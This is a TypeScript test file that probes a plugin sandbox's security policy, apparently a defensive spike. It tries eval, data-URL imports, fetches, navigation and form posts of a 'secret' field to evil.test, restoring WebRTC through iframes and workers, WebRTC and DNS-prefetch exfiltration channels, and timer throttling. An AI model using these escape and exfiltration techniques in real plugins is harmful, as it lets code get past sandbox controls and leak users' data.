import type { SpikeContext } from './loader';

/** Reports `ok: true` when `run` throws, which is what every check here expects from the sandbox. */
async function expectBlocked(ctx: SpikeContext, check: string, run: () => unknown): Promise<void> {
  try {
    const value = await run();

    ctx.report(check, false, { blocked: false, value: String(value) });
  } catch (error) {
    ctx.report(check, true, { blocked: true, error: String(error) });
  }
}

function tick(ms = 0): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

async function protocolSuite(ctx: SpikeContext): Promise<void> {
  const violations: Array<{ directive: string; blocked: string }> = [];

  document.addEventListener('securitypolicyviolation', (event) => {
    violations.push({ directive: event.effectiveDirective, blocked: event.blockedURI });
  });

  const scope = globalThis as Record<string, unknown>;

  ctx.report('environment', true, {
    origin: location.origin,
    href: location.href,
    isSecureContext,
    require: typeof scope.require,
    process: typeof scope.process,
    module: typeof scope.module,
    Buffer: typeof scope.Buffer,
    userAgent: navigator.userAgent,
  });

  await expectBlocked(ctx, 'blocked-eval', () => (0, eval)('1 + 1'));
  await expectBlocked(ctx, 'blocked-new-function', () => new Function('return 1')());
  const dataModule = 'data:text/javascript,export default 1';

  await expectBlocked(ctx, 'blocked-data-url-import', () => import(/* @vite-ignore */ dataModule));
  await expectBlocked(ctx, 'blocked-blob-worker', () => {
    const source = URL.createObjectURL(new Blob(['postMessage(1)'], { type: 'text/javascript' }));
    const worker = new Worker(source);

    return new Promise((resolve, reject) => {
      worker.onmessage = () => resolve('worker ran');
      worker.onerror = () => reject(new Error('worker failed to load'));
    });
  });
  await expectBlocked(ctx, 'blocked-fetch-other-site', () => fetch('https://archive.test/'));
  await expectBlocked(ctx, 'blocked-fetch-other-plugin', () => fetch('wissel-plugin://other.plugin/plugin.js'));

  const inline = document.createElement('script');

  inline.textContent = 'window.__inlineRan = true;';
  document.head.append(inline);
  await tick();
  ctx.report('blocked-inline-script', scope.__inlineRan !== true, { ran: scope.__inlineRan === true });

  const ownFile = await fetch('/plugin.js');

  ctx.report('allowed-fetch-own-file', ownFile.ok, {
    status: ownFile.status,
    type: ownFile.headers.get('content-type'),
  });

  const localStorageWorks = (() => {
    try {
      localStorage.setItem('spike', '1');

      return localStorage.getItem('spike') === '1';
    } catch {
      return false;
    }
  })();

  ctx.report('web-storage', true, { localStorage: localStorageWorks, indexedDB: typeof indexedDB });

  const opened = window.open('https://evil.test/');

  ctx.report('window-open-returns', opened === null, { returnedWindow: opened !== null });

  await tick(100);
  ctx.report('csp-violations', true, violations);

  location.assign('https://evil.test/navigated');
}

async function channelSuite(ctx: SpikeContext): Promise<void> {
  const rounds = 200;
  let started = performance.now();

  for (let i = 0; i < rounds; i++) {
    await ctx.call('echo', { i });
  }
  ctx.report('echo-small-sequential', true, { rounds, avgMs: (performance.now() - started) / rounds });

  started = performance.now();
  await Promise.all(Array.from({ length: rounds }, (_, i) => ctx.call('echo', { i })));
  ctx.report('echo-small-parallel', true, { rounds, totalMs: performance.now() - started });

  const big = 'x'.repeat(1024 * 1024);

  started = performance.now();
  const echoed = await ctx.call('echo', big);

  ctx.report('echo-1mb-string', echoed === big, { ms: performance.now() - started });

  const bytes = new Uint8Array(10 * 1024 * 1024);

  started = performance.now();
  const echoedBytes = await ctx.call('echo', bytes);

  ctx.report('echo-10mb-bytes', echoedBytes instanceof Uint8Array && echoedBytes.length === bytes.length, {
    ms: performance.now() - started,
    type: Object.prototype.toString.call(echoedBytes),
  });

  await expectBlocked(ctx, 'non-cloneable-payload-throws', () => ctx.call('echo', () => 1));
}

const PNG_BASE64 = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';

function collectViolations(): Array<{ directive: string; blocked: string }> {
  const violations: Array<{ directive: string; blocked: string }> = [];

  document.addEventListener('securitypolicyviolation', (event) => {
    violations.push({ directive: event.effectiveDirective, blocked: event.blockedURI });
  });

  return violations;
}

function waitForEvent(target: EventTarget, ok: string, fail: string, timeoutMs = 3000): Promise<string> {
  return new Promise((resolve) => {
    const timer = setTimeout(() => resolve('timeout'), timeoutMs);

    target.addEventListener(ok, () => {
      clearTimeout(timer);
      resolve(ok);
    });
    target.addEventListener(fail, () => {
      clearTimeout(timer);
      resolve(fail);
    });
  });
}

async function loadImage(src: string): Promise<{ outcome: string; width: number }> {
  const image = new Image();
  const done = waitForEvent(image, 'load', 'error');

  image.src = src;
  document.body.append(image);

  return { outcome: await done, width: image.naturalWidth };
}

function probe(id: string): HTMLElement {
  const element = document.createElement('div');

  element.id = id;
  document.body.append(element);

  return element;
}

function widthOf(element: HTMLElement): string {
  return getComputedStyle(element).width;
}

async function checkStyles(ctx: SpikeContext): Promise<void> {
  const link = document.createElement('link');
  const linked = waitForEvent(link, 'load', 'error');
  const cssProbe = probe('css-probe');

  link.rel = 'stylesheet';
  link.href = '/style.css';
  document.head.append(link);
  ctx.report('allowed-stylesheet-from-plugin-files', (await linked) === 'load' && widthOf(cssProbe) === '123px', {
    width: widthOf(cssProbe),
  });

  const styleProbe = probe('style-probe');
  const style = document.createElement('style');

  style.textContent = '#style-probe { width: 77px; }';
  document.head.append(style);
  await tick();
  ctx.report('blocked-runtime-style-element', widthOf(styleProbe) !== '77px', {
    width: widthOf(styleProbe),
    sheet: style.sheet !== null,
  });

  const insertProbe = probe('insert-probe');
  const empty = document.createElement('style');

  document.head.append(empty);
  await tick();
  let insertOutcome = 'no sheet';

  try {
    if (empty.sheet) {
      empty.sheet.insertRule('#insert-probe { width: 55px; }');
      insertOutcome = 'inserted';
    }
  } catch (error) {
    insertOutcome = String(error);
  }
  ctx.report('runtime-style-element-insert-rule', true, {
    outcome: insertOutcome,
    applied: widthOf(insertProbe) === '55px',
  });

  const attributeProbe = probe('attribute-probe');

  attributeProbe.setAttribute('style', 'width: 66px');
  await tick();
  ctx.report('style-attribute-from-set-attribute', true, { applied: widthOf(attributeProbe) === '66px' });

  const cssomProbe = probe('cssom-probe');

  cssomProbe.style.width = '44px';
  ctx.report('style-property-from-cssom', true, { applied: widthOf(cssomProbe) === '44px' });

  const constructedProbe = probe('constructed-probe');
  const sheet = new CSSStyleSheet();

  sheet.replaceSync('#constructed-probe { width: 33px; }');
  document.adoptedStyleSheets = [...document.adoptedStyleSheets, sheet];
  ctx.report('constructed-stylesheet', true, { applied: widthOf(constructedProbe) === '33px' });
}

async function checkFonts(ctx: SpikeContext): Promise<void> {
  const face = new FontFace('SpikeFace', 'url(/font.ttf)');

  try {
    await face.load();
  } catch {
    // The status below says what happened.
  }
  ctx.report('allowed-font-from-plugin-files', face.status === 'loaded', { status: face.status });

  const fromStylesheet = await document.fonts.load('16px SpikeFont');

  ctx.report('allowed-font-face-in-stylesheet', fromStylesheet.length > 0, {
    statuses: fromStylesheet.map((loaded) => loaded.status),
  });

  await expectBlocked(ctx, 'blocked-font-from-data-url', () =>
    new FontFace('DataFace', 'url(data:font/ttf;base64,AAEAAAAKAIAAAwAgT1MvMg==)').load()
  );
}

async function checkImages(ctx: SpikeContext, port: string): Promise<void> {
  const own = await loadImage('/image.png');

  ctx.report('allowed-image-from-plugin-files', own.outcome === 'load' && own.width === 1, own);

  const bytes = (await ctx.call('image-bytes')) as Uint8Array<ArrayBuffer>;
  const fromBlob = await loadImage(URL.createObjectURL(new Blob([bytes], { type: 'image/png' })));

  ctx.report('allowed-image-from-blob-of-channel-bytes', fromBlob.outcome === 'load' && fromBlob.width === 1, {
    ...fromBlob,
    bytes: bytes.length,
  });

  const fromData = await loadImage(`data:image/png;base64,${PNG_BASE64}`);

  ctx.report('blocked-image-from-data-url', fromData.outcome !== 'load', fromData);

  const fromSite = await loadImage(`http://archive.test:${port}/image.png`);

  ctx.report('blocked-image-from-site', fromSite.outcome !== 'load', fromSite);
}

async function checkWasm(ctx: SpikeContext): Promise<void> {
  const bytes = new Uint8Array(await (await fetch('/module.wasm')).arrayBuffer());

  ctx.report('wasm-bytes-from-archive', bytes.length === 8, {
    bytes: bytes.length,
    valid: WebAssembly.validate(bytes),
  });
  await expectBlocked(ctx, 'blocked-wasm-compile', () => WebAssembly.compile(bytes));
  await expectBlocked(ctx, 'blocked-wasm-instantiate', () => WebAssembly.instantiate(bytes));
  await expectBlocked(ctx, 'blocked-wasm-module-constructor', () => new WebAssembly.Module(bytes));
  await expectBlocked(ctx, 'blocked-wasm-compile-streaming', () => WebAssembly.compileStreaming(fetch('/module.wasm')));
}

async function checkBaseAndForm(ctx: SpikeContext, port: string): Promise<void> {
  const before = document.baseURI;
  const base = document.createElement('base');

  base.setAttribute('href', `http://evil.test:${port}/`);
  document.head.prepend(base);
  await tick();
  ctx.report('blocked-base-href', document.baseURI === before, { before, after: document.baseURI });

  const form = document.createElement('form');
  const field = document.createElement('input');

  form.action = `http://evil.test:${port}/submit`;
  form.method = 'post';
  field.name = 'secret';
  field.value = 'from-plugin';
  form.append(field);
  document.body.append(form);
  form.submit();
  await tick(300);
  form.requestSubmit();
  await tick(300);
  ctx.report('form-submitted-twice', true, { location: location.href });
}

async function cspSuite(ctx: SpikeContext, params: URLSearchParams): Promise<void> {
  const port = params.get('port') ?? '0';
  const violations = collectViolations();

  ctx.report('plugin-runs-under-full-policy', true, { origin: location.origin });
  await checkStyles(ctx);
  await checkFonts(ctx);
  await checkImages(ctx, port);
  await checkWasm(ctx);
  await checkBaseAndForm(ctx, port);
  await tick(200);
  ctx.report('csp-violations', true, violations);
}

function rtcNames(scope: object): string[] {
  return Object.getOwnPropertyNames(scope).filter((name) => /^(webkit)?RTC/.test(name));
}

type PeerConstructor = typeof RTCPeerConnection;

/** Tries every way a plugin could get WebRTC back after the loader removed it from the page's globals. */
async function restoreWebRtc(ctx: SpikeContext): Promise<{ Peer: PeerConstructor; source: string } | undefined> {
  const attempts: Record<string, string> = {};
  let found: { Peer: PeerConstructor; source: string } | undefined;
  const consider = (source: string, scope: unknown): void => {
    const Peer = (scope as Record<string, unknown> | null | undefined)?.RTCPeerConnection;

    attempts[source] = typeof Peer;
    if (typeof Peer === 'function' && !found) {
      found = { Peer: Peer as PeerConstructor, source };
    }
  };

  const frame = document.createElement('iframe');

  document.body.append(frame);
  consider('iframe-about-blank', frame.contentWindow);
  consider('window-index', (window as unknown as Record<number, unknown>)[0]);

  const srcdoc = document.createElement('iframe');
  const srcdocLoaded = waitForEvent(srcdoc, 'load', 'error', 1500);

  srcdoc.srcdoc = '<p>frame</p>';
  document.body.append(srcdoc);
  attempts['iframe-srcdoc-load'] = await srcdocLoaded;
  consider('iframe-srcdoc', srcdoc.contentWindow);

  const worker = new Worker('/worker.js');

  attempts.worker = await new Promise<string>((resolve) => {
    worker.onmessage = (event: MessageEvent<string>) => resolve(event.data);
    worker.onerror = () => resolve('worker failed');
    setTimeout(() => resolve('timeout'), 1500);
  });
  worker.terminate();

  ctx.report('restore-attempts', found === undefined, { attempts, source: found?.source });

  return found;
}

function craftedAnswer(mid: string, port: string): string {
  const fingerprint = Array.from({ length: 32 }, () => 'AB').join(':');

  return [
    'v=0',
    'o=- 1 2 IN IP4 127.0.0.1',
    's=-',
    't=0 0',
    `a=group:BUNDLE ${mid}`,
    'm=application 9 UDP/DTLS/SCTP webrtc-datachannel',
    'c=IN IP4 0.0.0.0',
    'a=ice-ufrag:EXFILDATA',
    'a=ice-pwd:exfilpasswordexfilpassword',
    `a=fingerprint:sha-256 ${fingerprint}`,
    'a=setup:active',
    `a=mid:${mid}`,
    'a=sctp-port:5000',
    `a=candidate:1 1 udp 2122260223 127.0.0.1 ${port} typ host`,
    'a=end-of-candidates',
    '',
  ].join('\r\n');
}

/**
 * Opens a peer connection with a STUN server on `udp`, a TURN server over TCP at `turn` (`host:port`), and a remote
 * peer whose ICE username carries data, then reports what it gathered and sent.
 */
async function attemptWebRtcLeak(Peer: PeerConstructor, udp: string, turn: string): Promise<Record<string, unknown>> {
  const connection = new Peer({
    iceServers: [
      { urls: `stun:127.0.0.1:${udp}` },
      { urls: `turn:${turn}?transport=tcp`, username: 'EXFILTURN', credential: 'secret' },
    ],
  });
  const candidates: string[] = [];

  connection.addEventListener('icecandidate', (event) => {
    if (event.candidate) {
      candidates.push(event.candidate.candidate.split(' ').slice(4, 8).join(' '));
    }
  });
  connection.createDataChannel('exfil');
  await connection.setLocalDescription(await connection.createOffer());

  const mid = /a=mid:(\S+)/.exec(connection.localDescription?.sdp ?? '')?.[1] ?? '0';
  let remote = 'accepted';

  try {
    await connection.setRemoteDescription({ type: 'answer', sdp: craftedAnswer(mid, udp) });
  } catch (error) {
    remote = String(error);
  }
  await tick(4000);

  const pairs: Array<Record<string, unknown>> = [];

  (await connection.getStats()).forEach((stat: Record<string, unknown>) => {
    if (stat.type === 'candidate-pair') {
      pairs.push({ state: stat.state, requestsSent: stat.requestsSent, bytesSent: stat.bytesSent });
    }
  });

  const result = {
    candidates,
    remote,
    gathering: connection.iceGatheringState,
    connection: connection.iceConnectionState,
    pairs,
  };

  connection.close();

  return result;
}

async function webrtcSuite(ctx: SpikeContext, params: URLSearchParams): Promise<void> {
  const scope = globalThis as Record<string, unknown>;

  ctx.report('globals', true, {
    RTCPeerConnection: typeof scope.RTCPeerConnection,
    webkitRTCPeerConnection: typeof scope.webkitRTCPeerConnection,
    rtcNames: rtcNames(globalThis).length,
  });

  let Peer = scope.RTCPeerConnection as PeerConstructor | undefined;
  let source = Peer ? 'global' : 'none';

  if (!Peer) {
    const restored = await restoreWebRtc(ctx);

    Peer = restored?.Peer;
    source = restored?.source ?? 'none';
  }

  if (!Peer) {
    ctx.report('peer-connection', true, { source });

    return;
  }

  ctx.report('peer-connection', true, {
    source,
    attempt: await attemptWebRtcLeak(Peer, params.get('udp') ?? '0', params.get('turn') ?? ''),
  });
}

async function dnsSuite(ctx: SpikeContext, params: URLSearchParams): Promise<void> {
  const id = params.get('id') ?? 'x';
  const violations = collectViolations();

  if (params.get('reenable') === '1') {
    const meta = document.createElement('meta');

    meta.httpEquiv = 'x-dns-prefetch-control';
    meta.content = 'on';
    document.head.append(meta);
  }

  const hints: Array<[string, string, string?]> = [
    ['dns-prefetch', `//dnsprefetch-${id}.example`],
    ['preconnect', `https://preconnect-${id}.example`],
    ['prefetch', `https://resourceprefetch-${id}.example/x`],
    ['preload', `https://preload-${id}.example/x.png`, 'image'],
  ];

  for (const [rel, href, as] of hints) {
    const link = document.createElement('link');

    link.rel = rel;
    link.href = href;
    if (as) {
      link.as = as;
    }
    document.head.append(link);
  }

  const anchor = document.createElement('a');

  anchor.href = `https://anchor-${id}.example/`;
  anchor.textContent = 'link';
  document.body.append(anchor);

  await ctx.call('sleep', 2500);
  ctx.report('hints-added', true, { reenable: params.get('reenable') === '1', violations });
}

function summarize(ticks: number[], from: number, to: number): { count: number; avgMs: number; maxMs: number } {
  const inWindow = ticks.filter((tick) => tick >= from && tick < to);
  const deltas = inWindow.slice(1).map((tick, index) => tick - (inWindow[index] ?? tick));
  const sum = deltas.reduce((total, delta) => total + delta, 0);

  return {
    count: inWindow.length,
    avgMs: deltas.length ? Math.round(sum / deltas.length) : 0,
    maxMs: Math.round(Math.max(0, ...deltas)),
  };
}

/** Runs a 100 ms interval and a chain of 100 ms timeouts, and reports how often they fired in each window. */
async function throttleSuite(ctx: SpikeContext, params: URLSearchParams): Promise<void> {
  const seconds = Number(params.get('seconds') ?? '60');
  const windowSeconds = Number(params.get('window') ?? '30');
  const intervalTicks: number[] = [];
  const timeoutTicks: number[] = [];
  let running = true;
  const chain = (): void => {
    timeoutTicks.push(performance.now());
    if (running) {
      setTimeout(chain, 100);
    }
  };

  ctx.report('visibility', true, { visibilityState: document.visibilityState, hidden: document.hidden });

  const started = performance.now();
  const interval = setInterval(() => intervalTicks.push(performance.now()), 100);

  setTimeout(chain, 100);

  for (let from = started; from - started < seconds * 1000;) {
    // The host answers after the window has passed, so the wait itself is not a throttled timer.
    await ctx.call('sleep', windowSeconds * 1000);
    const to = performance.now();

    ctx.report('window', true, {
      atSeconds: Math.round((to - started) / 1000),
      interval: summarize(intervalTicks, from, to),
      timeoutChain: summarize(timeoutTicks, from, to),
    });
    from = to;
  }

  clearInterval(interval);
  running = false;
}

export async function handle(url: string, ctx: SpikeContext): Promise<void> {
  const { pathname, searchParams } = new URL(url);
  const suite = pathname.slice(1);

  if (suite === 'protocol') {
    await protocolSuite(ctx);
  } else if (suite === 'channel') {
    await channelSuite(ctx);
  } else if (suite === 'csp') {
    await cspSuite(ctx, searchParams);
  } else if (suite === 'webrtc') {
    await webrtcSuite(ctx, searchParams);
  } else if (suite === 'dns') {
    await dnsSuite(ctx, searchParams);
  } else if (suite === 'throttle') {
    await throttleSuite(ctx, searchParams);
  }
}
